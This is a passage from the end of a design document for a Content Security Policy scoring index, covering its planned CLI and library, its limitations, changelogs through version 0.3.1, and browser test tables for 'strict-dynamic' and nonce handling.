**Scheme sources in general.** `https:` in `script-src` allows script from any HTTPS origin on the internet, which is a wildcard wearing a tie. It scores as one. `data:` is worse in practice than its row suggests, because a `data:` URL in `script-src` means injected markup can carry its own payload with no external fetch at all, and the only reason it does not score below `'unsafe-inline'` is that it still needs a tag to be injected.

**Report-only policies alongside enforced ones.** Scored per rule 1: only the enforced policy counts, and the report-only one is a flag. This is a common and good deployment pattern (test the tighter policy in report-only, then promote it), and it is worth being clear that the score will not move until the promotion happens.

---

## 11. Tooling

There is a JavaScript implementation now: the calculator at [mechanicaldrake.com/lab/csp-index](https://mechanicaldrake.com/lab/csp-index), which runs entirely in your browser. The Python library is still not written. The intent is a library `csp_index` exposing a `compute_score()` call that takes the header string and a dict of other response headers, plus a CLI wrapping it:

```bash
csp-index --url https://example.com
csp-index --header "script-src 'nonce-VOSYT20SImp81YScafJexg==' 'strict-dynamic'"
csp-index --file headers.json
csp-index --url https://example.com --json --min-score 7.5 --model-version 0.3.0
```

JSON output carries `csp_score`, `rating`, `model_version`, the per-category breakdown with raw value, applied modifier and weight, the list of modifiers applied, and the flags from Sections 5 and 6 (`report_only_present`, `sandboxed`, `weak_nonce`, `static_nonce`, `strict_dynamic`, `strict_dynamic_no_nonce`, and so on). The `--min-score` gate requires `--model-version` for the reason given in Section 8.

The library is designed to be callable from [csp-lab](https://github.com/JGillam/csp-lab) pipelines, so that a bulk CSP dataset can get a score column and the classification work in `docs/csp-component-classifications.md` can be cross-referenced against it. That is the main reason determinism is a hard requirement: rescoring 750,000+ policies has to produce the same answers on Tuesday that it produced on Monday.

Four uses I have in mind, roughly in order of how much I want them to exist: a CI gate that fails the build when a policy regresses below a pinned threshold, a reproducible number to put in a penetration test report next to the remediation guidance, bulk scoring for research on how CSP quality is actually trending, and developer tooling (an IDE plugin, a proxy extension) that shows the score while someone is editing the policy.

---

## 12. Limitations and Future Work

**Header-only analysis.** This scores a string. It does not know whether nonces are regenerated per request (beyond the two-fetch check in rule 8), whether the policy is served on every page or only the home page, or whether a service worker is rewriting things on the way out.

**No context sensitivity.** `form-action 'self'` scores 0.92 whether the site is a banking login or a recipe blog. Weighting risk by what the application actually does requires knowledge that is not in the header, and building it in would break determinism. `'strict-dynamic'` has the same problem in a sharper form: whether it is safe to let trusted scripts load whatever they like depends on whose scripts they are, and you cannot tell that from the header (Section 6.1).

**Allowlist quality.** This is the biggest one. The rubric charges you for having an external host allowlist, but it cannot tell `script-src https://cdn.a-careful-partner.com` from `script-src https://a-cdn-that-hosts-user-uploads.example`, and in practice that difference is the whole ballgame. The Weichselbaum result mentioned in Section 6.1 is really a result about allowlist quality: roughly three quarters of distinct allowlist policies were bypassable, mostly through what the allowlist contained. Scoring this properly means maintaining a list of known-bypassable origins, which is a data maintenance problem, and it is the most valuable thing this project could add.

**Dynamic policies.** Per-request generation, `<meta>` overrides (rule 9), and service-worker-managed policies are all outside header-level static analysis.

### Candidates for 0.4

Finer origin-count rows for Data Egress, once the csp-lab dataset can set the thresholds (Section 6.8). `media-src` and `font-src` in the egress blend, if someone makes the case. Some way to score what `'strict-dynamic'` delegates, which probably needs an input the header does not carry. `worker-src`, which is a small but growing isolation-bypass surface. A conditional weight for `base-uri` that rises when nonces are in use, per the open question in Section 4. Allowlist quality scoring against a maintained list of known-bypassable CDN origins. And a credit for Subresource Integrity used alongside an allowlist, since SRI is the one thing that actually hardens a CDN allowlist.

Several more came out of 0.3.1. Each is a real problem, and each is either a ranking change or a rule 8 change, which is why they wait:

- **The 0.10 nonce credit on the host-list rows of Section 6.1.** In the 0.3.1 sweep (Section 13) this is the one place left where adding a nonce or hash to an otherwise well-formed list raises the score. I would delete it. It moves every nonce-plus-hosts policy down by 0.8 points, which is a ranking change and not a bug fix.
- **What rule 8 does with a nonce that fails it.** A static nonce is one an attacker can copy off any page, which makes it `'unsafe-inline'` for injected `<script>` elements. Scoring it as no nonce, or on the 0.65 row under `'strict-dynamic'`, is too generous. A list holding only a failing nonce (`script-src 'nonce-abc123'`, or the same in `style-src`) matches no row in Section 6.1 or 6.6, which Section 6 says is a bug in this document; the JavaScript implementation scores it as absent. And rule 10 treats `'unsafe-inline'` beside a failing nonce as active when browsers ignore it, which is the pessimism 0.3.1 froze in place. These three want one redesign, not three patches.
- **`blob:` against `'strict-dynamic'`.** Both are powers handed to script that is already running, and `'strict-dynamic'` is the larger one (it loads from anywhere, `blob:` included). But `script-src blob:` scores 0.90 and `script-src 'strict-dynamic' blob:` scores 0.95, because rule 7 discards the `blob:` before its deduction is charged. The same shape was already in 0.3.0 with a nonce: 0.85 against 0.90.
- **Deductions charged for tokens that do nothing.** `'unsafe-hashes'` with no hash to apply it to still costs 0.10, and `'wasm-unsafe-eval'` beside `'unsafe-eval'` (which already permits WebAssembly) costs a further 0.05.

### Calibration

Every weight, every rubric row, and every modifier percentage in this document is expert judgment. Mine, mostly, informed by what I see on tests and by the csp-lab dataset, but judgment all the same, and none of it has been validated against outcomes. What would make it better: correlation against known-exploited CSP configurations from public advisories, a serious look at whether the rubric rows rank real-world bypass difficulty in the right order, and enough people disagreeing with specific numbers in public that the numbers get defended or changed. If you have incident data that would help calibrate any of this, I would very much like to talk.

0.3 is the first revision I have changed because of incident data, and it was one incident. I used it to find out what the model could not see, and then tried hard not to fit the numbers to it (Section 13 lists what I tested and threw away). More incidents where somebody has recorded the outcome policy by policy would be the most useful thing anyone could send me.

---

## 13. What Changed Since 0.2

### 0.3.1

0.3.1 is a patch. It fixes places where the 0.3 rubrics disagreed with how browsers enforce a policy, or scored a looser list above a tighter one, and it makes no new calls about weights or rankings. Examples A through F score exactly what they scored under 0.3.0. It is still a new `model_version`, so a pinned CI gate does not move until you repin it.

1. Rule 7 fires on `'strict-dynamic'` alone. Hosts, schemes, `'self'` and `'unsafe-inline'` are discarded from a script list whether or not it has a valid nonce or hash, except as rule 10 says (rule 7).
2. `'strict-dynamic'` with no nonce or hash at all scores 0.95 and sets a new `strict_dynamic_no_nonce` flag. It was 0.65, or lower when the lowest-row rule picked up hosts and schemes the browser ignores (Section 6.1, Example G).
3. The 0.65 row covers `'strict-dynamic'` with a nonce that fails rule 8, now even when a valid nonce or hash sits beside it (Section 6.1).
4. When a list's only nonces fail rule 8, its `'unsafe-inline'` stays active under `'strict-dynamic'`, frozen at 0.3.0's pessimism until 0.4 (rule 10).
5. A `'nonce-'` token that fails the CSP3 grammar, such as an empty `'nonce-'`, is dropped, because browsers do not treat it as a nonce. 0.3.0 treated it as a weak nonce (rule 8).
6. Rule 7 does not fire for a list written in `script-src-attr` itself, because WebKit ignores `'strict-dynamic'` there (rule 7).
7. The `strict_dynamic` flag is set whenever rule 7 fires and the list has a nonce or hash of any strength. That now includes a weak nonce, since the browser honours it and whatever it admits can load anything (Section 6.1).
8. In the style rubric, `'self'` scores 0.90 with or without a nonce or hash. 0.3 scored `'self' 'nonce-...'` at 0.95, above `'self'` alone (Section 6.6, Example H).
9. Rule 5 now says outright that a context which resolves to nothing scores 0.00 in the worse-of comparison. The JavaScript implementation skipped it, so `script-src-attr 'none'` written alone scored 1.00 while every `<script>` ran (rule 5).

What moves, against 0.3.0:

- **Up:** `'strict-dynamic'` with no nonce or hash (to 0.95 from 0.65 or lower), the same with an empty `'nonce-'` (from 0.05), and a failing nonce with `'strict-dynamic'` and hosts or schemes but no `'unsafe-inline'` (to 0.65 from 0.50, 0.40 or 0.10).
- **Down:** a failing nonce with `'strict-dynamic'` and a valid nonce or hash (0.90 to 0.65); `style-src 'self'` with a nonce or hash (0.95 to 0.90 on style, at most 0.04 on the score); and, in the implementation only, a script or style policy that writes just one of the `-elem` / `-attr` pair.

**The evidence for rule 7.** The spec is unambiguous. The script pre-request and post-request checks (CSP3 §6.7.1.1 and §6.7.1.2) accept a matching nonce, then matching integrity metadata. Next, if the list contains `'strict-dynamic'`, they return "Blocked" for a parser-inserted request and "Allowed" for any other, without ever reaching the source-list match. The inline check (§6.7.3.2) returns "Does Not Allow" for script as soon as it sees `'strict-dynamic'`, whether or not `'unsafe-inline'` is there. Neither step asks whether the list has a nonce or hash. §8.2 says the same in prose: host-source and scheme-source expressions, `'unsafe-inline'` and `'self'` "will be ignored when loading script."

All three engines implement it that way, with no nonce condition (source read in December 2026):

- **Chromium.** `CSPSourceListAllowAllInline` in `third_party/blink/renderer/core/frame/csp/source_list_directive.cc` refuses `'unsafe-inline'` for any script directive with `allow_dynamic` set. In `csp_directive_list.cc`, a script request that is not parser-inserted is allowed on `allow_dynamic` alone, and a request that matches the source list is still refused when `CheckDynamic` is true, with the console note "'strict-dynamic' is present, so host-based allowlisting is disabled."
- **WebKit.** In `Source/WebCore/page/csp/ContentSecurityPolicySourceList.cpp`, parsing `'strict-dynamic'` in `script-src`, `script-src-elem` or `default-src` clears `'self'` and `'unsafe-inline'`, and host and scheme sources after it are not parsed at all.
- **Gecko.** `nsCSPDirective::permits` in `dom/security/nsCSPUtils.cpp` follows the spec's numbered steps. On `'strict-dynamic'` it blocks parser-inserted requests and allows every other one before it reaches the source list, and its inline check refuses `'unsafe-inline'` the same way. The parser (`nsCSPParser.cpp`) has a console warning for exactly this case, `strictDynamicButNoHashOrNonce`.

I also ran the cases. `repro/` in this repository serves one page per policy, with a probe for each way script or style can get in. It reads what happened from the server's request log, so it needs no browser driver. Chromium 158 and WebKitGTK 2.52.6 gave identical results on every probe. WebKitGTK is WebKit's Linux port, and its CSP code is the same WebCore code Safari runs. I could not run Firefox where I tested, so Gecko rests on the source above. `H` is an allowed cross-origin host, `U` a host that is never listed, `N` a valid 16-byte nonce.

| Script policy | File from own origin | File from `H` | Inline, no nonce | Event handler | Inline with the page's nonce, then `createElement` from `U` |
|---|---|---|---|---|---|
| `script-src 'self' H` | runs | runs | blocked | blocked | blocked |
| `script-src 'strict-dynamic' 'self' H` | blocked | blocked | blocked | blocked | blocked |
| `script-src 'strict-dynamic' 'unsafe-inline' http: https:` | blocked | blocked | blocked | blocked | blocked |
| `default-src 'strict-dynamic' 'self' H` | blocked | blocked | blocked | blocked | blocked |
| `script-src 'nonce-N' 'strict-dynamic' 'self' H` | blocked | blocked | blocked | blocked | runs, and so does `U` |
| `script-src 'nonce-abc123' 'strict-dynamic' 'unsafe-inline' 'self' H` | blocked | blocked | blocked | blocked | runs, and so does `U` |

| Style policy | Sheet from own origin | Sheet from `U` | Sheet from `U` with nonce | `<style>`, no nonce | `<style>` with nonce | `style=` attribute |
|---|---|---|---|---|---|---|
| `style-src 'self'` | applied | blocked | blocked | blocked | blocked | blocked |
| `style-src 'self' 'nonce-N'` | applied | blocked | applied | blocked | applied | blocked |
| `style-src 'nonce-N'` | blocked | blocked | applied | blocked | applied | blocked |

The second and third script rows are the bug: 0.3.0 scored them 0.50 and 0.05, and they run nothing. The last script row shows that a nonce rule 8 rejects is still a nonce to the browser. The second style row admits everything the first does and more, which is why it cannot score higher.

Two more cases, which are where the engines part company or where a policy looks like something it is not:

| Script policy | Event handler, Chromium | Event handler, WebKit | Anything else |
|---|---|---|---|
| `script-src 'none'; script-src-attr 'strict-dynamic' 'unsafe-inline'` | blocked | **runs** | blocked |
| `script-src 'nonce-' 'strict-dynamic' 'unsafe-inline' http: https:` | blocked | blocked | blocked |

The first is why rule 7 does not fire for a list written in `script-src-attr`: WebKit's parser only recognises `'strict-dynamic'` in `script-src`, `script-src-elem` and `default-src` (the same `ContentSecurityPolicySourceList.cpp`), so the `'unsafe-inline'` stays live there. Scoring the spec's reading would give that policy 0.95 for injected event handlers that fire in Safari. The second is the empty-nonce case from rule 8, and it runs nothing in either engine, exactly like Example G.

**Why a patch and not 0.4.** Rule 7, the empty-nonce rule and the `script-src-attr` limit now say what the spec and the engines already do. The style change is the 0.3 script fix, applied to the other table it belonged in. All of it brings the rubrics back in line with design goals this document already states (browser-accurate semantics, and tightening never lowers the score), and none of it moves a worked example. The two values that are judgment, 0.95 and 0.65, are argued below. Where 0.3.1 could not be both browser-accurate and safe without redesigning rule 8, it keeps 0.3.0's numbers (rule 10) and leaves the redesign to 0.4, so no possibly static nonce scores higher than it did.

**The sweep.** To look for the same pattern elsewhere, I took 24 source lists (`'none'`, `'self'`, host lists, wildcards, scheme sources, `'unsafe-inline'`, the eval keywords, `blob:`, `'strict-dynamic'` in several forms, and weak nonces with and without `'strict-dynamic'`), put each in all nine scored directives, and compared the value before and after adding a valid nonce, and again after adding a hash. Adding either one allows more, unless it switches `'unsafe-inline'` off, so the value should not otherwise rise. Under 0.3.0 it rose in 48 of the 432 pairs. Under 0.3.1 it rises in 24:

- 12 are lists with `'unsafe-inline'` in `script-src` or `style-src`, and there the rise is correct: a valid nonce or hash switches `'unsafe-inline'` off (rule 10), so adding one tightens the list.
- 6 are the host-list rows of Section 6.1, which give a nonce 0.10 of credit. That is judgment call 6 under 0.3 below, and Section 12 has it for 0.4.
- 6 are a list holding only a nonce that fails rule 8 (in `style-src`, `'strict-dynamic'` beside it allows nothing), which matches no row at all (Section 12).

Nothing outside script and style can show the pattern, because every other list drops nonces and hashes before a row is chosen (Section 6).

**Judgment calls in 0.3.1.**

1. **0.95 for `'strict-dynamic'` with no nonce or hash, and not 1.00.** Against injected markup it is the same protection as `'none'`, and the empty-list reading gives 1.00. I went with 0.95 because the keyword still hands running script the power to load anything, and this table charges for that kind of power everywhere else (Section 6.1). Example G would score 4.4 at 1.00. Anything at 0.90 or above satisfies the tightening goal.
2. **0.65 for `'strict-dynamic'` with a nonce that fails rule 8, and 0.05 when `'unsafe-inline'` is written beside it.** Under 0.3.0 the same browser behaviour scored 0.65, 0.50, 0.40, 0.10 or 0.05, depending on which ignored tokens happened to be in the list. 0.3.1 keeps the two values 0.3.0 gave lists without hosts. The two lists that get them behave identically in a browser, and I would rather keep that wrinkle than raise a possibly static nonce in a patch. The alternative was 0.05 for every failing nonce under `'strict-dynamic'`. That is the right value for a static nonce and too harsh for a fresh short one, and choosing between them is the rule 8 redesign (Section 12).

The rest of this section is about 0.3.0.

0.3 is a much smaller revision than 0.2 was. It adds one category, turns one rule the right way round, and fixes a few rows that were scoring a looser list above a tighter one. Every score computed under 0.2 is a different number now, so check the `model_version` on anything you are comparing.

### What changed

1. Data Egress is a new category. It scores `connect-src` and `img-src` (each falling back to `default-src`), blends them 70/30, is worth 0.20 of the score, and sits outside the script cap. The seven categories from 0.2 keep their weights relative to one another and are worth the other 0.80 (Sections 4, 6.8 and 8).
2. Rule 2 takes the per-category maximum across multiple enforced policies. 0.2 took the minimum, which on a higher-is-better scale picks the loosest policy, and it let a second header containing only `upgrade-insecure-requests` take a 9.0 to 0.0 (rule 2).
3. A script list holding a valid nonce or hash and nothing else scores 0.95, up from 0.85, and now ranks above `'strict-dynamic'` at 0.90. Under 0.2, removing `'strict-dynamic'` from that list lowered the score (Section 6.1).
4. `'self'` plus a nonce scores as `'self'`, at 0.70. 0.2 put it in the nonce-only row at 0.85 (Section 6.1).
5. A host source with a bare `*` for its host (`https://*`, `*:443`) is a wildcard. 0.2 counted it as one external host (rule 11).
6. The scorer sets a `strict_dynamic` flag when rule 7 fires. The flag never changes the score (Section 6.1).
7. "Tightening never lowers the score" is written down as a design goal (Section 3).
8. Rule 7 now says outright that it applies to script lists only, and the JavaScript implementation agrees with it. It had been discarding hosts and schemes from every list that inherited a nonce and `'strict-dynamic'` from `default-src` (rule 7).
9. Tokens that allow nothing in the list being scored are dropped before a row is chosen, so `script-src 'report-sample'` scores as an empty list and not as an absent one (Section 6).

### What I tested and threw away

Before settling on the above I scored each candidate against 25 hand-built policies and the enforced policies from 84 live sites, and generated 247 pairs of policies where the second is the first with exactly one thing tightened. The live sample is homepage headers from well-known sites, so it is small and it is biased, and I used it as a sanity check and nothing more. Three alternatives did not survive.

**Egress as an eighth weighted category under the cap.** This was the smallest possible change, and it was nearly a no-op. The cap binds on most real policies, so fixing `connect-src` moved the score in 7 of 50 test pairs.

**Charging `'strict-dynamic'` for what it delegates.** I tried a second score for where running code can load more code from, with `'strict-dynamic'` scored like a wildcard, because from the point of view of a script that is already trusted that is what it is. Of everything I tried it did the most for the incident that started all this, and that was the problem with it. It left the recommended strict CSP topping out at 8.3 however good the rest of the policy was, and it handed `'unsafe-inline'` policies credit for a tidy host list, to the point of rating `'self' 'unsafe-inline'` above `*`. I cannot tell from a header whether a page loads scripts that someone else controls, and without knowing that I would have been marking down the best available XSS defense on every site in order to be right about some of them.

**Two separate numbers.** Reporting injection and egress side by side would have spared me picking the 0.80/0.20 split. But the egress number on its own ranks `script-src * 'unsafe-inline' 'unsafe-eval'` with a tight `connect-src` above a nonce policy with none, and people will quote one number whether you hand them two or not.

### Judgment calls in 0.3

1. **The 0.80/0.20 split.** This is the number I am least sure of. At 0.20, a policy with no egress limits tops out at 8.0, so nothing reaches Strong without one. At 0.15 the ceiling would be 8.5, and a policy with perfect injection values could reach Strong with no egress limit at all, which is the outcome I was trying to get rid of. I did not go higher because egress is a second line of defense, and every point it gets comes out of the categories that stop the attack from starting (Section 8).
2. **Egress outside the cap.** It means a policy can score above zero while doing nothing about script injection. I think Example F earns its 1.8. If you think nothing should score while `script-src` is open, this is the rule to argue with (Section 8).
3. **70/30 between `connect-src` and `img-src`.** Round numbers, not measurements. The order is the only part I am confident of (Section 6.8).
4. **The 0.00 wildcard row in the egress table**, where every other table says 0.10. Consistency would have said 0.10. I went with what the row is actually worth (Section 6.8).
5. **Nonce-only at 0.95.** The order relative to `'strict-dynamic'` I will defend. The size of the gap is a guess (Section 6.1).
6. **The 0.10 nonce credit on the host-list rows, which I left alone.** Under the tightening goal it is suspect for the same reason the `'self'` plus nonce row was: adding a nonce allows more, and the score goes up. I did not touch it because I wanted this revision to stay small, and I would like to hear the case for it before I delete it (Section 6.1). Section 12 now makes the case for deleting it in 0.4.
7. **A host list still scores below `'strict-dynamic'`.** A policy with a nonce, two vendor hosts and tight egress scores 6.4. Example A, which is the shape that let the Optimizely second stage load, scores 7.2. On that one incident the ranking is backwards, and I left it that way on purpose. Weichselbaum et al. is still the best evidence there is on host lists against XSS, XSS has not gone anywhere, and the only change I found that flips the ranking is the one I threw away above. The gap was 3.0 points under 0.2 and it is 0.8 now. If you think it should be zero, or negative, this is the item to open an issue on.

---

## 14. What Changed Since 0.1

This section is carried over from 0.2 as written. Where it says "this version," it means 0.2.

Version 0.1 was a reasonable first pass that did not survive contact with the specification. Splitting the changes into two lists, because they deserve different amounts of argument.

### Fixes to spec contradictions and undefined behavior

1. `Content-Security-Policy-Report-Only` is now partitioned out and reported as a flag rather than being vaguely "treated as absent, though it may be noted separately" (rule 1).
2. Multiple enforced policies are scored independently with a per-category minimum, replacing 0.1's "use the most restrictive effective value per directive," which is not a defined operation on source lists (rule 2).
3. Duplicate directive names within one policy now resolve to the first occurrence, per CSP3 §2.2.1, which is the opposite of what a dictionary-based parser does by default (rule 3).
4. Keyword matching is specified as whole-token, so `'wasm-unsafe-eval'` is no longer penalized as `'unsafe-eval'` (rule 4).
5. Fallback chains now include `script-src-elem` / `script-src-attr` and `style-src-elem` / `style-src-attr`, scored as the worse of the two contexts, instead of 0.1's single "directive else `default-src`" step (rule 5).
6. An enforced `sandbox` without `allow-scripts` now raises Script, Object and Style to at least 0.98; under 0.1 a fully sandboxed page with no other directives landed on that scale's worst possible result (rule 6).
7. `'strict-dynamic'` with a valid nonce now discards host, scheme, `'self'` and `'unsafe-inline'` tokens before scoring, which fixes 0.1 scoring the spec's own recommended backward-compatible strict policy near the bottom of its script rubric because `https:` matched a wildcard row (rule 7).
8. The script rubric is a base value plus deductions instead of a first-match tree, which gives `script-src 'none'` a defined result (it had none) and stops `'strict-dynamic'` plus a nonce plus `'unsafe-eval'` from being scored as though the `eval()` were the only thing in the directive. The deduction tokens take no part in choosing the base row, so nothing is charged for twice (Section 6.1).
9. Nonces must decode to at least 16 bytes to count, and `--url` mode fetches twice to catch static nonces; 0.1 accepted any string after the `'nonce-'` prefix, including its own example (rule 8).
10. `'strict-dynamic'` without a nonce is now scored at 0.65 as a very restrictive misconfiguration, where 0.1 called it "meaningless" and gave it no matching row at all (Section 6.1).
11. The `frame-ancestors` `'self'` row, which was unreachable in 0.1's first-match tree because the 1-2 entries row sat above it, is gone; Frame Embedding, Form Actions and Frame Content are now keyed on the external origin count alone, with `'self'` not counted, which makes those tables exhaustive and stops a strictly more restrictive policy from scoring below a looser one (Sections 6.3, 6.4, 6.7).
12. `X-Frame-Options` now applies only when no enforced policy contains `frame-ancestors`, replacing a gate that would have credited `frame-ancestors *` plus `X-Frame-Options: DENY` (Section 7).
13. A modifier is now defined once, as an assignment of a protection value to the category, replacing 0.1's two conflicting definitions (a cap on maximum contribution in the prose, a proportional reduction in the formula) (Section 7).
14. The `Permissions-Policy` modifier is deleted, because it has no relationship to CSS injection and its maximum effect of 0.045 points on 0.1's scale could never change a displayed score (Section 7).
15. `require-trusted-types-for 'script'` closes a share of whatever exposure the script directive still has, instead of being a rubric row worth full credit, since it only covers DOM XSS sinks (Section 6.1).
16. `navigate-to`, which 0.1 listed as a no-fallback control and as a v2 scoring candidate, is removed from this document entirely, since it was struck from CSP3 and no browser implements it (Section 4).
17. The companion project is correctly named [csp-lab](https://github.com/JGillam/csp-lab); 0.1 called it "csp-analysis," which is not a repository that exists (Section 11).
18. Every rubric table is exhaustive: a keyword-only source list scores as an empty one, every `'none'` row covers the empty list, `base-uri` gained the scheme-source row the other tables already had, and rule 2 states its order of operations. 0.1's first-match trees left several legal source lists undefined, and "take the lowest applicable row" is only a rule if a row always applies (Sections 5 and 6).
19. The JSON field `index` is renamed `csp_score`, `rating` and `model_version` are always emitted, and the CI gate `--min-score` now requires a pinned model version (Section 8).
20. The claim that `script-src *; object-src *` is "arguably worse than no CSP" is dropped, since no defensible model can score it worse than absence; it is no better than no CSP, and the real harm is the false sense of security (Section 1).
21. Frame Content is added as a seventh category, scoring `frame-src` through its real chain of `frame-src` to `child-src` to `default-src`; 0.1 scored `object-src` at 0.15 and did not score `frame-src` at all, which had the weights pointing at the dead attack and away from the live one (Sections 4 and 6.7).

### Judgment calls you may want to argue with

1. **The scale runs upward now.** 0.2 is a 0 to 10 score where higher is better, and 0.1 was a 1 to 10 index where lower was better. Every number quoted from 0.1 in this document is on that old scale. The reasoning: the posture scores people actually meet in the wild run higher-is-better (OpenSSF Scorecard's 0 to 10, Mozilla Observatory, Lighthouse, and the letter grades from SSL Labs and securityheaders.com), while CVSS runs the other way because it measures the severity of one vulnerability and its readers know that convention going in. This number describes the posture of a control, and it will be read by developers and managers who will never open this document. The tell was that an earlier draft of 0.2 needed a warning label in Section 8 explaining that lower was better; a scale that has to be captioned is pointing the wrong way. Better to do it now, before anyone implements against a score or depends on one.
2. **The script cap.** `csp_score = 10 * min(weighted, p_script)` is the largest structural change in this version and the one most likely to be wrong in some edge case I have not thought of. It exists because 0.1 put a policy with no `script-src` and everything else perfect in the comfortable middle of its range with a reassuring label (Section 8).
3. **Script weight 0.40, object weight 0.05.** Moving script up from 0.35 and object down from 0.15 is a claim about how much plugin content still matters in 2026. I think it is obviously right; I also thought 0.15 was fine six months ago (Section 4).
4. **X-Frame-Options credited at 0.80 and 0.60**, where 0.1 allowed only 40% and 25% of the missing directive's value back. This follows from treating what is held back as deployment fragility, and reasonable people will land on different values (Section 7).
5. **The allowlist rows**, specifically 0.50 for 1-2 origins, 0.40 for 3+, and the flat 0.10 credit for adding a nonce without `'strict-dynamic'`. The count thresholds are round numbers, not measurements (Section 6.1).
6. **The 16-byte nonce cutoff.** CSP3 says SHOULD, not MUST, and treating a 12-byte nonce as no nonce at all is a sharp cliff for what is arguably still decent entropy (rule 8).
7. **Trusted Types closing 25% and 35% of the remaining gap.** The gap between the two tiers is small and I am not certain the `trusted-types` allowlist directive earns a separate tier at all (Section 6.1).
8. **Adding `frame-src` at 0.05 and paying for it out of the script weight.** Taking the 0.05 from script (0.45 down to 0.40) is defensible because the cap already governs any policy with a weak script directive, so the change is close to invisible where script is bad and small where script is good. The alternative was to shave the other five, which would have moved more numbers for less reason. Either way, every score computed under 0.1 or under an early draft of 0.2 is now a different number, which is the cost of a new category and the whole argument for `model_version` (Sections 4 and 8).

---

## 15. References

- [W3C Content Security Policy Level 3](https://www.w3.org/TR/CSP3/)
- [OWASP Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- [Mitigating XSS with a Strict Content Security Policy (Google)](https://csp.withgoogle.com/docs/strict-csp.html)
- [Google CSP Evaluator](https://csp-evaluator.withgoogle.com/)
- ["CSP Is Dead, Long Live CSP!" Weichselbaum, Spagnuolo, Lekies, Janc (CCS 2016)](https://dl.acm.org/doi/10.1145/2976749.2978363)
- [Bypassing CSP with Policy Injection (PortSwigger Research)](https://portswigger.net/research/bypassing-csp-with-policy-injection)
- ["World's Largest Brands Infected With Malware Via Optimizely" Scott Helme (Report URI, November 2026)](https://blog.report-uri.com/worlds-largest-brands-infected-with-malware-via-optimizely/)
- [MDN: Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy)
- [csp-lab: experimenting with gathering CSP data / statistics](https://github.com/JGillam/csp-lab)

---

The practical point of all this is small and specific: when you hand someone a CSP finding, you should be able to say "this policy scores 2.1, here are the three directives that put it there, and here is what it looks like after you fix them," instead of "you have a CSP but it is not very good."

So please tear this apart. I want to know which rubric rows produce a number you disagree with, which of the judgment calls in Sections 13 and 14 you think are wrong and why, and especially whether any real policy you score by hand comes out different from what this document says it should. Open an issue, and bring the header that broke it.
